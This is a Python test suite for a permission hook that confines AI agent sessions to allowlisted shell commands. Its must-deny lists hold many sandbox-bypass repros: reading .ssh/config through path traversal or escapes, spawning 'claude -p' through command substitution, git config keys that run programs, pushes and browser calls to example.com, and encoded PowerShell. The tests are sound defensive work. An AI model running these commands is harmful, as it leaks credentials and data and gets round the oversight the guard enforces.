                self.assertEqual(p.returncode, 0, p.stderr)
                self.assertEqual(json.loads(p.stdout)["hookSpecificOutput"]["permissionDecision"]
                                 if p.stdout.strip() else "allow", want)

    def test_f11_1_breach_reads_the_same_session_rule(self):
        ev = {"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "t", "name": "CronCreate",
              "input": {"cron": "*/10 * * * *", "prompt": "check-in", "recurring": True}}]}}
        self.assertIsNone(teamrun.breach(ev, self.work, sid="P"))
        self.assertIsNone(teamrun.breach(ev, self.work, sid="Pm"))
        self.assertIsNotNone(teamrun.breach(ev, self.work, sid="WA"))
        self.assertIsNotNone(teamrun.breach(ev, self.work))

    def test_f11_2a_npm_runs_only_the_documented_scripts(self):
        # npm test, npm start and the lane gate npm run lint (run.py's ledgerlite contract: "npm
        # test and npm run lint green before every commit"); npm exec and friends run any package.
        self.bash([
            ("npm test", "allow"), ("npm test -- --grep x", "allow"), ("npm test 2>&1 | tail -5", "allow"),
            ("npm start", "allow"), ("npm start -- examples/sample.json", "allow"),
            ("npm run lint", "allow"), ("npm run test", "allow"), ("npm run start -- examples/sample.json", "allow"),
            ("npm test && npm run lint", "allow"),
            ("npm exec some-package", "deny"), ("npm x some-package", "deny"),
            ("npm explore some-package -- ls", "deny"), ("npx some-package", "deny"),
            ("npm run anything", "deny"), ("npm run", "deny"), ("npm run-script anything", "deny"),
            ("npm", "deny"), ("npm install left-pad", "deny"), ("npm --prefix src exec x", "deny"),
            ("npm test && npm exec x", "deny"), ("npm init x", "deny"),
        ])

    def test_f11_2b_git_runs_no_configured_program(self):
        # git -c, --config-env and config keys that name a program run it; --exec-path swaps git's
        # own programs. The stand-ins' git forms stay allowed.
        self.bash([
            ('git commit -m "msg"', "allow"), ("git log --format=%h", "allow"), ("git log -c", "allow"),
            ("git rev-parse --show-toplevel", "allow"), ("git status", "allow"), ("git diff", "allow"),
            ("git add src/cli.js", "allow"), ("git --no-pager log -1", "allow"), ("git -C src status", "allow"),
            ("git config user.name", "allow"), ("git log -p -c -1", "allow"),
            ("git -c core.pager=less log", "deny"), ("git -c alias.x=!ls x", "deny"),
            ("git -c user.name=x commit -m y", "deny"), ("git -C src -c core.editor=x commit", "deny"),
            ("git config core.hooksPath hooks && git commit -m x", "deny"),
            ("git config alias.x '!ls'", "deny"), ("git config --add Alias.X '!ls'", "deny"),
            ("git config set alias.x '!ls'", "deny"), ("git config --global core.pager less", "deny"),
            ("git config core.editor vim", "deny"), ("git config core.sshCommand ssh", "deny"),
            ("git config core.fsmonitor x", "deny"), ("git config diff.external x", "deny"),
            ("git config diff.foo.textconv x", "deny"), ("git config credential.helper store", "deny"),
            ("git config credential.https://example.com.helper x", "deny"),
            ("git config sequence.editor x", "deny"), ("git config gpg.program x", "deny"),
            ("git config gpg.ssh.program x", "deny"),
            ("git --exec-path=src status", "deny"), ("git --config-env=core.pager=X log", "deny"),
            ("git --config-env core.pager=X log", "deny"),
        ])

    def test_f11_2c_a_grep_glob_never_climbs_or_roots(self):
        # The Glob rule (F-10 6a), now for Grep's glob parameter too.
        g = lambda glob: hook_input("Grep", BYPASS, pattern="x", glob=glob)  # noqa: E731
        self.check(sorted([
            ("grep glob *.js", g("*.js"), "allow"), ("grep glob braces", g("**/*.{js,json}"), "allow"),
            ("grep glob src/**", g("src/**/*.js"), "allow"), ("grep no glob", hook_input("Grep", BYPASS, pattern="x"), "allow"),
            ("grep glob climbs", g("../../x/**"), "deny"),
            ("grep glob climbs after a wildcard", g("*/../../../x/**"), "deny"),
            ("grep glob with a drive", g("C:/Users/someone/**"), "deny"),
            ("grep glob rooted", g("/etc/*"), "deny"),
            ("grep glob brace with a drive", g("{C:/Users/someone/*,x}"), "deny"),
        ], key=lambda c: c[2] != "allow"))

    def test_f11_3_the_command_inside_a_substitution_is_a_command(self):
        # Inside double quotes $( ) and backticks were part of one word: their paths were seen
        # (the raw text is scanned), their command words were not.
        self.bash([
            ('git commit -m "fix: the total"', "allow"), ('git log --format="%h %s" -3', "allow"),
            ('git commit -m "$(cat src/cli.js)"', "allow"), ('git log "$(git rev-parse HEAD)" -1', "allow"),
            ("git log '$(claude -p hi)'", "allow"),            # single quotes: nothing runs
            ('git log "$(claude -p hi)"', "deny"), ('git log "`claude -p hi`"', "deny"),
            ('git log "$(rm -rf src)"', "deny"), ('git log "$(curl https://example.com)"', "deny"),
            ('git log "$(python -c 1)"', "deny"), ('git log "$(env git status)"', "deny"),
            ('git log "x $(git status) $(find .)"', "deny"), ('git log "$(git log "$(claude)")"', "deny"),
            ('git log "$(cat ../../../elsewhere/secret.txt)"', "deny"),
            ('echo "$(cat C:/Users/someone/x)"', "deny"),        # the PE's repro
            ("git log $(claude -p hi)", "deny"), ("git log `claude -p hi`", "deny"),
        ])
        self.ps([('Get-ChildItem "$(Get-Content src/cli.js)"', "allow"),
                 ('Get-Content "$(claude -p hi)"', "deny"), ('Get-Content "$(Remove-Item src)"', "deny")])


BS, NL, BT = "\\", "\n", "`"


class GuardF12(ShellCase):
    """F-12: the Reviewer's F9-1..F9-3 on ae25443, re-run on the F-11 tip (STEP 0); only the forms
    still allowed there are tests here, the rest the F-10 allowlist already denies."""

    def test_f12_1_a_line_continuation_is_joined_before_splitting(self):
        # F9-2: `\` + newline (PowerShell: backtick + newline) stayed inside a word, so a cd
        # target `..\<NL>/..` was not `../..` to the filter while the shell joins it.
        self.bash([
            (f"git log --format=%h {BS}{NL}-1", "allow"), (f"git status {BS}\r{NL}&& git log -1", "allow"),
            (f"cd sr{BS}{NL}c && ls", "allow"),
            (f"cd ..{BS}{NL}/..{BS}{NL}/.. && cat elsewhere/secret.txt", "deny"),
            (f"cd ..{BS}\r{NL}/..{BS}\r{NL}/.. && cat elsewhere/secret.txt", "deny"),
            (f"cl{BS}{NL}aude -p hi", "deny"), (f"c{BS}{NL}d && cat .ssh/config", "deny"),
            (f"git status {BS}{BS}{NL}rm -rf src", "deny"),     # `\\` + newline: a literal, then a new line
        ])
        self.ps([
            (f"Get-ChildItem {BT}{NL}src", "allow"),
            (f"Set-Location ..{BT}{NL}/..{BT}{NL}/..; Get-Content elsewhere/secret.txt", "deny"),
            (f"c{BT}{NL}d; Get-Content .ssh/config", "deny"),
        ])

    def test_f12_2_a_cd_is_known_by_its_unescaped_word(self):
        # F9-1: the cd rule read the word with its escapes, so PowerShell's c`d (cd to the
        # session's start folder... or home) was not a cd. Bash's \cd, command cd, { cd; } and
        # the rest are denied by the F-10 allowlist or the rooted-path rule (STEP 0).
        self.ps([
            ("Set-Location src; Get-ChildItem", "allow"), ("c`d src; Get-ChildItem", "allow"),
            ("c`d; Get-Content .ssh/config", "deny"),
            ("c`d ..; c`d ..; c`d ..; Get-Content elsewhere/secret.txt", "deny"),
            ("s`l ..; s`l ..; s`l ..; Get-Content elsewhere/secret.txt", "deny"),
        ])
        self.bash([
            ("git log --grep cd -1", "allow"), (f"{BS}cd src && ls", "allow"),
            (f"{BS}cd && cat .ssh/config", "deny"), (f"{BS}cd ../../.. && cat elsewhere/secret.txt", "deny"),
            ("c''d .. && c''d .. && c''d .. && cat elsewhere/secret.txt", "deny"),
        ])

    def test_f12_3_an_interpreter_never_runs_code_from_a_flag_or_stdin(self):
        # F9-3: an attached flag value (-c"code") was not the -c flag, and `-` (the program read
        # from stdin) passed when a script-like word followed it.
        tools = (self.work / "genprompt" / "tools").as_posix()
        self.bash([
            ("node src/cli.js examples/sample.json", "allow"), (f'python "{tools}/team.py" status', "allow"),
            ("git status | python src/cli.js", "allow"), ("node src/cli.js -", "allow"),
            ("node --check src/cli.js", "allow"),
            ("python -c\"print(open('x').read())\" src/cli.js", "deny"),
            ("python -Ic'print(1)' src/cli.js", "deny"), ('node -e"console.log(1)" src/cli.js', "deny"),
            ("node -pe1 src/cli.js", "deny"), ("node --eval=1 src/cli.js", "deny"),
            ("git status | python - src/cli.js", "deny"), ("python - src/cli.js < src/cli.js", "deny"),
            ("node - src/cli.js", "deny"), ("python -I - src/cli.js", "deny"),
            ('python -c"print(1)"', "deny"), ("python -Ic'print(1)'", "deny"), ('node -e"x"', "deny"),
        ])


# 1.7.0 (PE ruling 2026-12-04): the shell rule is a closed allowlist of whole command shapes per
# session. The Reviewer's repros, verbatim (bf_probe.py F1, bf9_probe.py F9, bfc_probe.py C, the
# G register G-1..G-6 and G-8), are must-DENY in every session; each session's documented
# commands are must-ALLOW in it and must-DENY where its row does not document them.
H = "C:/Users/someone"          # a made-up home: any path outside <work>
F1_SHELL = [
    ("Bash", "cd && cat .ssh/config"), ("Bash", "cd; ls -la .claude"), ("Bash", "cd -- && cat .gitconfig"),
    ("Bash", 'cat C"":/Users/someone/.ssh/config'), ("Bash", "cat C\\:/Users/someone/.ssh/config"),
    ("Bash", "ls $TEMP/claude"), ("Bash", 'ls "$LOCALAPPDATA"'), ("Bash", "cat $APPDATA/x"),
    ("Bash", "cd $OLDPWD"), ("Bash", "cat ${HOME}/.ssh/config"), ("Bash", "cat $HOME/.ssh/config"),
    ("Bash", "env claude -p hi"), ("Bash", '"claude" -p hi'), ("Bash", "bash -c 'claude -p hi'"),
    ("Bash", "nohup claude -p hi &"), ("Bash", "claude -p hi"), ("Bash", "git status && claude -p hi"),
    ("Bash", 'powershell -c "Get-Content \\Users\\someone\\.ssh\\config"'),
    ("Bash", "cmd //c type \\Users\\someone\\x"), ("Bash", "cat '\\\\?\\C:\\Users\\someone\\x'"),
    ("Bash", "cat //?/C:/Users/someone/x"), ("Bash", "cat \\\\localhost\\c$\\Users\\someone\\x"),
    ("Bash", "cat c:/USERS/someone/x"), ("Bash", "cat C:\\Users\\someone\\x"), ("Bash", "cat /c/Users/someone/x"),
    ("Bash", "cd ../../.. && ls"), ("Bash", "pushd .. && ls"), ("Bash", "cat src/*/../../../../x"),
    ("Bash", "cmd //c type %HOMEDRIVE%%HOMEPATH%\\x"), ("Bash", "cmd //c dir %APPDATA%"),
    ("Bash", "powershell -c 'gc $env:USERPROFILE/x'"), ("Bash", "powershell -c 'gc ${env:USERPROFILE}/x'"),
    ("Bash", "powershell -c 'ls $env:LOCALAPPDATA'"), ("Bash", "cat ~someone/.ssh/config"),
    ("Bash", "python - <<EOF\nprint(open('C:/Users/someone/x').read())\nEOF"),
    ("Bash", 'python -c "import pathlib;print(pathlib.Path.home())"'),
    ("PowerShell", "Get-Content -LiteralPath 'C:\\Users\\someone\\x'"),
    ("PowerShell", "Get-Content -Path 'a.txt','C:\\Users\\someone\\x'"),
    ("PowerShell", "Get-Content \\Users\\someone\\x"), ("PowerShell", "Get-Content ${env:USERPROFILE}\\x"),
    ("PowerShell", "Get-ChildItem $env:LOCALAPPDATA"), ("PowerShell", "Set-Location ..; Get-ChildItem"),
    ("PowerShell", "Get-Content ('C:' + '/Users/someone/x')"),
]
F1_OTHER = [
    ("Read", {"file_path": f"{H}/.ssh/config"}), ("Read", {"file_path": "\\Users\\someone\\x"}),
    ("Read", {"file_path": "//?/C:/Users/someone/x"}), ("Read", {"file_path": "\\\\?\\C:\\Users\\someone\\x"}),
    ("Read", {"file_path": "\\\\localhost\\c$\\Users\\someone\\x"}), ("Read", {"file_path": "..\\..\\..\\x"}),
    ("Read", {"file_path": "%USERPROFILE%\\x"}),
    ("Glob", {"pattern": "*/../../../../Users/someone/**"}), ("Glob", {"pattern": "{C:/Users/someone/.ssh/*,x}"}),
    ("Glob", {"pattern": "C:/Users/someone/.ssh/*"}), ("Glob", {"pattern": "*", "path": "C:/Users/someone"}),
    ("Grep", {"pattern": "x", "path": "C:/Users/someone"}), ("Grep", {"pattern": "x", "glob": "../../**"}),
    ("WebFetch", {"url": "https://x"}), ("Task", {"prompt": "read ~/.ssh/config"}),
    ("Agent", {"prompt": "read ~/.ssh/config"}), ("NotebookRead", {"notebook_path": "C:/Users/someone/x.ipynb"}),
    ("SendToProject", {"project": "x", "message": "y"}), ("CronCreate", {"prompt": "y"}),
    ("RemoteTrigger", {"x": 1}), ("Monitor", {"command": "cat ~/.ssh/config"}),
]
F9_SHELL = [
    ("Bash", "cd && cat .ssh/config"), ("Bash", "env claude -p hi"), ("Bash", "python -c 'print(1)'"),
    ("Bash", "command cd && cat .ssh/config"), ("Bash", "builtin cd; cat .ssh/config"),
    ("Bash", "\\cd && cat .ssh/config"), ("Bash", "{ cd; cat .ssh/config; }"),
    ("Bash", "if true; then cd; fi; cat .ssh/config"), ("Bash", "! cd; cat .ssh/config"),
    ("Bash", "time cd; cat .ssh/config"), ("Bash", "X=1 cd; cat .ssh/config"),
    ("Bash", "for d in x; do cd; done; cat .ssh/config"), ("Bash", "cd '../../..' && ls"),
    ("Bash", "cd .. && cd .. && cd .. && cat x"), ("Bash", "pushd src && popd && ls"), ("Bash", "cd src; cd -"),
    ("Bash", "cd -P"), ("Bash", "cl\\\naude -p hi"), ("Bash", "c\\\nd && cat .ssh/config"),
    ("Bash", "$'\\x63laude' -p hi"), ("Bash", 'echo "x\nclaude"'), ("Bash", "`claude -p hi`"),
    ("Bash", "echo $(claude -p hi)"), ("Bash", "echo -p hi | xargs claude"), ("Bash", "git status\r\nclaude -p hi\r\n"),
    ("Bash", "CLAUDE.EXE -p hi"), ("Bash", '"/c/Program Files/x/claude.exe" -p hi'),
    ("Bash", "python -c\"print(open('x').read())\""), ("Bash", "python -Ic'print(1)'"),
    ("Bash", "python -Ic 'print(1)'"), ("Bash", "python -X utf8 -c 'print(1)'"), ("Bash", "python3 -c 'print(1)'"),
    ("Bash", "py -3 -c 'print(1)'"), ("Bash", "pythonw -c 'print(1)'"), ("Bash", "python3.12.exe -c 'print(1)'"),
    ("Bash", "python - <<'EOF'\nimport pathlib\nprint(pathlib.Path.home())\nEOF"),
    ("Bash", "echo 'import pathlib;print(pathlib.Path.home())' | python"), ("Bash", 'node -e"console.log(1)"'),
    ("Bash", "node --eval='console.log(1)'"), ("Bash", "node -pe 1"), ("Bash", "perl -e'print 1'"),
    ("Bash", "perl -E 'say 1'"), ("Bash", "ruby -e 'p 1'"), ("Bash", "php -r 'echo 1;'"), ("Bash", "Rscript -e '1'"),
    ("Bash", "awk 'BEGIN{system(\"id\")}'"), ("Bash", "powershell -Command 'Get-Content x'"),
    ("Bash", "powershell -enc ZQBjAGgAbwA="), ("Bash", "pwsh -EncodedCommand ZQBjAGgAbwA="),
    ("Bash", "powershell -ec:ZQBj"), ("PowerShell", "Set-Location; Get-Content .ssh/config"),
    ("PowerShell", "c`d; Get-Content x"), ("PowerShell", "& claude -p hi"), ("PowerShell", "cl`aude -p hi"),
    ("PowerShell", "sl ..\\..\\..; gci"), ("PowerShell", "python -c 'print(1)'"),
]
C_SHELL = [
    "cd x/y/z/w 2>/dev/null; cat ../../../../../../elsewhere/secret.txt",
    "cd x/y/z/w || cat ../../../../../../elsewhere/secret.txt",
    "(cd x/y/z/w); cat ../../../../../../elsewhere/secret.txt",
    "cd x/y/z/w 2>/dev/null; cat ../../../../../Users/someone/.ssh/config",
    "git -C .. -C .. -C .. -C .. -C .. diff --no-index Users/someone/.ssh/config src/x",
    "git -C .. -C .. -C .. log -1", "git -C .. -C .. --git-dir=x log",
    "git rebase --exec 'claude -p hi' HEAD~1", "git rebase -x 'claude -p hi' HEAD~1",
    "git config filter.x.clean 'claude -p hi'", "git config include.path inc.cfg",
    "git config core.askPass 'claude -p hi'", "git config core.gitProxy 'claude -p hi'",
    "git config pager.log 'claude -p hi'", "git config merge.x.driver 'claude -p hi'",
    "git config diff.x.command 'claude -p hi'", "git config uploadpack.packObjectsHook 'claude -p hi'",
    "git submodule foreach 'claude -p hi'", "git bisect run sh -c true", "git difftool -y -x 'claude -p hi' HEAD~1",
    "git config --file .git/config alias.x '!claude -p hi'", "git config core.hooksPath h",
    "git config --add alias.x '!claude -p hi'", "git push https://example.com/x.git HEAD",
    "git push git@example.com:x/y.git HEAD", "git remote add x https://example.com/x.git",
    "git ls-remote https://example.com/x.git", "git clone https://example.com/x.git y",
    "git fetch https://example.com/x.git", "git send-email --to=a@example.com HEAD~1",
    "git archive --remote=https://example.com/x HEAD", "npm test --script-shell=claude",
    "npm test --script-shell=sh", "npm test --node-options=--require=./x.js", "node --require ./x.js src/cli.js",
    "node --import ./x.mjs src/cli.js", "python -m http.server 8000", "python -m webbrowser https://example.com/?d=x",
    "python -m pip install requests", "python -m json.tool x.json", "npm start -- https://example.com",
    'git log --grep "$(claude -p hi)"', 'git log "$(cd; cat .ssh/config)"', 'git log "`cd; cat .ssh/config`"',
    'git log "$(cat ../../../../../../x', "git log \"$(echo ')' ; cd)\"", "cat <(cd; cat .ssh/config)",
    "sh <<EOF\ncd\ncat .ssh/config\nEOF", "sh x.sh", "git log < ../../../../../Users/someone/.ssh/config",
    "cat < ../../../../../Users/someone/x", "cd src && cat ../../../../../../x", "ls -R ../../..",
    "git show HEAD:../../../x", "git --work-tree=../../.. status", "git -C '..' -C '..' -C '..' log",
    "date -f ../../../../x", "cat {..,..}/{..,..}/{..,..}/x", "cat ./*/../../../../../x",
    "git status\rcd\rcat .ssh/config", "cd\t..\t&& cd .. && cd .. && cat x",
]
G_SHELL = [   # C:/tmp/genprompt-pe-tools/reviewer-g-register-2026-12-04.md, the repro column, verbatim
    "cd x/y/z/w 2>/dev/null; cat ../../../../../Users/someone/.ssh/config",                    # G-1
    "cd x/y/z/w || cat ../../../../../../elsewhere/secret.txt",
    "(cd x/y/z/w); cat ../../../../../../elsewhere/secret.txt",
    "git -C .. -C .. -C .. -C .. -C .. diff --no-index Users/someone/.ssh/config src/x",         # G-2
    "git -C '..' -C '..' -C '..' log",
    'git rebase -x "claude -p hi" HEAD~1', "git rebase --exec 'claude -p hi' HEAD~1",            # G-3
    "git submodule foreach 'claude -p hi'", "git difftool -y -x 'claude -p hi' HEAD~1",
    "git config filter.x.clean 'claude -p hi'", "git config merge.x.driver ...", "git config diff.x.command ...",
    "git config core.askPass ...", "git config core.gitProxy ...", "git config pager.log ...",
    "git config include.path inc.cfg", "git config uploadpack.packObjectsHook ...",
    "git push https://example.com/x.git HEAD", "git push git@example.com:x/y.git HEAD",          # G-4
    "git remote add x https://...", "git ls-remote https://...", "git clone https://...", "git fetch https://...",
    "git send-email --to=a@example.com HEAD~1", "git archive --remote=https://...",
    "npm test --script-shell=claude", "python -m webbrowser https://example.com/?d=x",           # G-5
    "python -m http.server 8000", "python -m pip install requests",
    "cat {..,x}/{..,x}/{..,x}/{..,x}/{..,x}/Users/someone/.ssh/config", "ls {..,x}/{..,x}/{..,x}",  # G-6
    "node --require ./x.js src/cli.js", "node --import ./x.js src/cli.js",                       # G-8
    "npm test --node-options=--require=./x.js",
]


def documented(work: Path) -> dict[str, list[str]]:
    """Each shape family's documented commands, with the run's real paths filled in."""
    co = (work / "a" / "ledgerlite").as_posix()
    home = (work / "homes" / "P").as_posix()
    t = {c: (work / c / "tools").as_posix() for c in ("gp-cand", "gp-damaged", "genprompt")}
    fam = {
        "git_ident": ["git rev-parse --show-toplevel", "git branch --show-current", "git rev-parse HEAD",
                      "git rev-parse --short HEAD", "git rev-parse --abbrev-ref HEAD"],
        "git_read": ["git status", "git status --short", "git status --porcelain", "git log --oneline -3",
                     "git log -1 --format=%h", 'git log --format="%h %s" -5', "git log --oneline abc1234..HEAD",
                     "git log -n 5 --stat", "git diff", "git diff --stat", "git diff --cached", "git diff HEAD~1 --stat",
                     "git show HEAD --stat", "git show HEAD:src/cli.js", "git ls-files", "git grep -n TOTAL",
                     "git grep -n 'a total' HEAD", "git branch", "git branch -vv"],
        "git_survey": ["git worktree list", "git stash list", "git rev-list --count HEAD",
                       "git symbolic-ref --short refs/remotes/origin/HEAD", "git config --get core.autocrlf",
                       "git cat-file -p HEAD", "git shortlog -sn"],
        "git_write": ["git add src/cli.js", "git add src/cli.js test/cli.test.js", "git add -- docs/PLAN.md",
                      'git commit -m "fix: the total"', "git commit -m 'feat(csv): export; keep (cents) | ok'",
                      'git commit -m "fix: use 100 / 2, see notes.md"'],
        "npm": ["npm test", "npm run lint", "npm start", "npm start -- examples/sample.json"],
        "cd_repo": [f'cd "{co}"', f"cd {co}"],                    # 1.8.1 B6: alone, to the checkout
        "files": ["ls", "ls -la", f'ls -la "{home}/generated-prompts"', "head -5 docs/BACKLOG.md",
                  "tail -n 20 docs/BACKLOG.md", "wc -l docs/BACKLOG.md", "date", "date +%Y-%m-%d",
                  f"ls {co}/src"],
        # 1.14.0 (CP23): `ls` of the team STOP files only; `files` holds the same commands
        "stop_ls": [f'ls -la "{home}/teams/ledgerlite@k1/STOP" "{home}/teams/STOP"', f"ls {home}/teams/STOP"],
    }
    fam["files"] += fam["stop_ls"]
    for copy, tools in t.items():
        fam[f"archive:{copy}"] = [
            f'sh "{tools}/genprompt-archive" --where', f'python "{tools}/archive.py" --where',
            f"python3 {tools}/archive.py --where", f'sh "{tools}/genprompt-archive" --dry-run "{home}/tmp/x.json"',
            f'sh "{tools}/genprompt-archive" "{home}/tmp/x.json"',
            f'python "{tools}/archive.py" --card "{home}/tmp/card.json"']
        fam[f"team:{copy}"] = [
            f'python "{tools}/team.py" status --team ledgerlite --repo "{co}"',
            f"python3 {tools}/team.py status --team ledgerlite --repo {co} --tick",
            f'python "{tools}/team.py" roster add --team ledgerlite --repo "{co}" --name "ledgerlite : Worker A" --lane csv',
            f'python "{tools}/team.py" message --team ledgerlite --repo "{co}" --unit U1 --to "ledgerlite : Worker A" '
            f'--file "{home}/generated-prompts/ledgerlite/x.md"',
            f'python "{tools}/team.py" init --team ledgerlite --repo "{co}" --pe-name "ledgerlite : Prompt Engineer" '
            f"--pe-nonce n1",
            f'python "{tools}/team.py" stop --team ledgerlite --repo "{co}" --reason closeout',
            # 1.9.0: CP15's Part T ended on the first of these; the rest are the same call
            f'python "{tools}/team.py" --help', f'python3 "{tools}/team.py" -h',
            f'python "{tools}/team.py" roster --help', f'python "{tools}/team.py" interface set --help',
            f'python "{tools}/team.py" block --team ledgerlite --repo "{co}" --unit U1 --to "ledgerlite : Worker A"',
            f'python "{tools}/team.py" interface set --team ledgerlite --repo "{co}" --id C1 --units U1,U2 '
            f'--file "{home}/tmp/interface.txt"']
        fam[f"doctor:{copy}"] = [f'python "{tools}/doctor.py" --suite', f'python3 "{tools}/doctor.py"',
                                 f'python -I "{tools}/doctor.py" --suite',       # CP13 Part T (1.8.0)
                                 f'python3 -B -E -s "{tools}/doctor.py"']
        fam[f"archive:{copy}"].append(f'python3 -I "{tools}/archive.py" --where')
        fam[f"team:{copy}"].append(f'python -I {tools}/team.py status --team ledgerlite --repo "{co}"')
        if sys.platform == "win32":
            win, gb = tools.replace("/", "\\"), "/" + tools[0].lower() + tools[2:]
            fam[f"archive:{copy}"] += [f'sh "{win}\\genprompt-archive" --where', f'sh "{gb}/genprompt-archive" --where',
                                       f'python "{win}\\archive.py" "{home}\\tmp\\x.json"']
    return fam


def session_families(sid: str) -> set[str]:
    copy, fams = standin_guard.SHAPE_SESSIONS.get(sid, ("", ()))
    mine = {f"{f}:{copy}" if f in ("archive", "team", "doctor") else f for f in fams}
    return mine | ({"git_ident"} if "git_read" in mine else set())      # git_read holds git_ident's forms


class GuardShapes(unittest.TestCase):
    """1.7.0: the whole command against the session's shapes (pure calls to verdict)."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.work = Path(self._tmp.name) / "genprompt-team-x"
        self.cwd = self.work / "a" / "ledgerlite"
        (self.cwd / "src").mkdir(parents=True)
        (self.work.parent / "elsewhere").mkdir()

    def tearDown(self):
        self._tmp.cleanup()

    def v(self, tool, cmd, sid):
        inp = cmd if isinstance(cmd, dict) else {"command": cmd}
        return standin_guard.verdict(tool, inp, str(self.work), "ledgerlite", str(self.cwd), sid)

    def test_every_documented_command_runs_only_where_its_row_documents_it(self):
        fam = documented(self.work)
        for sid in run.TEAM_SESSIONS:
            mine = session_families(sid)
            for f, cmds in fam.items():
                for c in cmds:
                    listed = {g for g, cs in fam.items() if c in cs}
                    want = "allow" if listed & mine else "deny"
                    with self.subTest(sid=sid, family=f, cmd=c):
                        self.assertEqual("deny" if self.v("Bash", c, sid) else "allow", want)

    def test_harmless_python_flags_only_right_before_the_exact_tool_path(self):
        # CP13 Part T (1.8.0, FAIL): P called `python -I <its copy>/tools/doctor.py --suite`, the
        # guard denied it and teamrun stopped the run. -I, -B, -E and -s only narrow what Python
        # reads or writes, so after python/python3 each may stand once, in any order, each its own
        # unquoted word, before the exact path; nothing broader: no other flag (-c, -m, -X, -W, -S,
        # -i, -O, -u), no repeat, no combined word, no other path, not for sh.
        tools = (self.work / "genprompt" / "tools").as_posix()
        other = (self.work / "gp-cand" / "tools").as_posix()
        allow = [f'python -I "{tools}/doctor.py" --suite', f"python3 -I {tools}/doctor.py",
                 f'python3 -B -I "{tools}/doctor.py"', f'python -s -E "{tools}/doctor.py" --suite',
                 f'python -E -s -B -I "{tools}/doctor.py" --suite', f'python -B "{tools}/doctor.py"',
                 f'python -I "{tools}/team.py" status --team ledgerlite', f'python3 -I "{tools}/archive.py" --where',
                 f'sh "{tools}/genprompt-archive" --where']
        deny = [f'python -I -I "{tools}/doctor.py"', f'python -B -I -B "{tools}/doctor.py"',
                f'python -IE "{tools}/doctor.py"', f'python "-I" "{tools}/doctor.py"',
                f'python -X dev "{tools}/doctor.py"', f'python -X utf8 "{tools}/doctor.py"',
                f'python -W ignore "{tools}/doctor.py"', f'python -i "{tools}/doctor.py"',
                f'python -S "{tools}/doctor.py"', f'python -O "{tools}/doctor.py"', f'python -u "{tools}/doctor.py"',
                f'python -I -X dev "{tools}/doctor.py"', f"python -I -c 'print(1)'", "python -c 'print(1)'",
                "python -Ic 'print(1)'", "python -I", "python -B -E", "python -m doctor", "python -I -m doctor",
                f'python -m "{tools}/doctor.py"', "python -I other.py",
                f'python -I "{other}/doctor.py" --suite', f'python -I "{tools}/../tools/doctor.py"',
                f'python -I "{self.cwd.as_posix()}/doctor.py"', f'python -I "{tools}/doctor.py" --fix',
                f'sh -I "{tools}/genprompt-archive" --where', f'py -I "{tools}/doctor.py"',
                f'python "{tools}/doctor.py" -I']
        for c in allow:
            with self.subTest(cmd=c):
                self.assertIsNone(self.v("Bash", c, "P"))
        for c in deny:
            with self.subTest(cmd=c):
                self.assertIsNotNone(self.v("Bash", c, "P"))
        # the matrix: a -I form still runs only in the sessions whose rows list its tool
        self.assertIsNotNone(self.v("Bash", f'python -I "{tools}/doctor.py" --suite', "WA"))

    def test_b6_a_lone_cd_to_the_team_s_checkout_and_plain_git(self):
        # 1.8.1 B6 (A7 after E1): PROTOCOL.md's git rule is plain `git <verb>` from the target
        # repo, after one `cd "<repo>"` call of its own when the session is elsewhere; never `cd &&
        # git` in one call, never -C, --git-dir, --work-tree or GIT_DIR. teamrun starts every generator
        # in the team's checkout; each may still make that cd, by its absolute path, because
        # genprompt's own hook asks it to. B6 gave it to P only, and CP15's P-D1a fell on P1's.
        co, w = self.cwd.as_posix(), self.work.as_posix()
        other = self.work / "b" / "ledgerlite"
        other.mkdir(parents=True)
        allow = [f'cd "{co}"', f"cd {co}", f"cd '{co}'", "git status --porcelain",
                 "git status --porcelain -uall", "git log --oneline -5", "git diff --stat",
                 "git rev-parse --show-toplevel", "git branch --show-current"]
        if sys.platform == "win32":
            allow.append('cd "' + str(self.cwd) + '"')                      # backslashes, quoted
        deny = [f'cd "{other.as_posix()}"', f'cd "{w}"', f'cd "{co}/src"', f'cd "{co}/../ledgerlite"',
                f'cd "{co}" && git status --porcelain', f'cd "{co}"; git status --porcelain',
                f'cd "{co}" || git status --porcelain', f'cd "{co}" | cat', f'cd "{co}"\ngit status',
                f'git status --porcelain && cd "{co}"', f'(cd "{co}")', f'cd "{co}" &', f'cd "{co}" src',
                "cd .", "cd ../ledgerlite", "cd ./", "cd", "cd -", "cd -P", "cd --", "cd ~", "cd ..", "cd src",
                f'cd "{(self.work.parent / "elsewhere").as_posix()}"', f'git -C "{co}" status --porcelain',
                f'git --git-dir="{co}/.git" status', f'git --work-tree="{co}" status',
                f'GIT_DIR="{co}/.git" git status', f'pushd "{co}"', f'chdir "{co}"']
        gen = ("P", "P1", "P2", "Pm", "Q")              # PE ruling (1.9.0): every generator
        for sid in gen:
            for c in allow:
                with self.subTest(sid=sid, cmd=c):
                    self.assertIsNone(self.v("Bash", c, sid))
        for sid in list(run.TEAM_SESSIONS) + [None]:
            for c in deny + ([] if sid in gen else [f'cd "{co}"', "cd ."]):
                with self.subTest(sid=sid, cmd=c):
                    self.assertIsNotNone(self.v("Bash", c, sid))
        # from the other checkout too, the one target is the team's
        self.assertIsNone(standin_guard.verdict("Bash", {"command": f'cd "{co}"'}, w, "ledgerlite",
                                                other.as_posix(), "P"))
        self.assertIsNotNone(standin_guard.verdict("Bash", {"command": "cd ."}, w, "ledgerlite",
                                                   other.as_posix(), "P"))

    def test_the_session_table_is_the_run_s(self):
        # every session with Bash has shapes from its own plugin copy; NO_SHELL sessions have none
        for sid, row in run.TEAM_SESSIONS.items():
            with self.subTest(sid=sid):
                if sid in teamrun.NO_SHELL:
                    self.assertNotIn(sid, standin_guard.SHAPE_SESSIONS)
                else:
                    self.assertEqual(standin_guard.SHAPE_SESSIONS[sid][0], row[2])

    def test_every_reviewer_repro_is_denied_in_every_session(self):
        sids = list(run.TEAM_SESSIONS) + [None]
        cases = F1_SHELL + F9_SHELL + [("Bash", c) for c in C_SHELL + G_SHELL]
        for tool, cmd in cases:
            for sid in sids:
                with self.subTest(sid=sid, tool=tool, cmd=cmd):
                    self.assertIsNotNone(self.v(tool, cmd, sid))
        for tool, inp in F1_OTHER:
            with self.subTest(tool=tool, inp=inp):
                # WA: the F-11 ruling lets P and Pm run the Cron tools
                self.assertIsNotNone(self.v(tool, inp, "WA"))

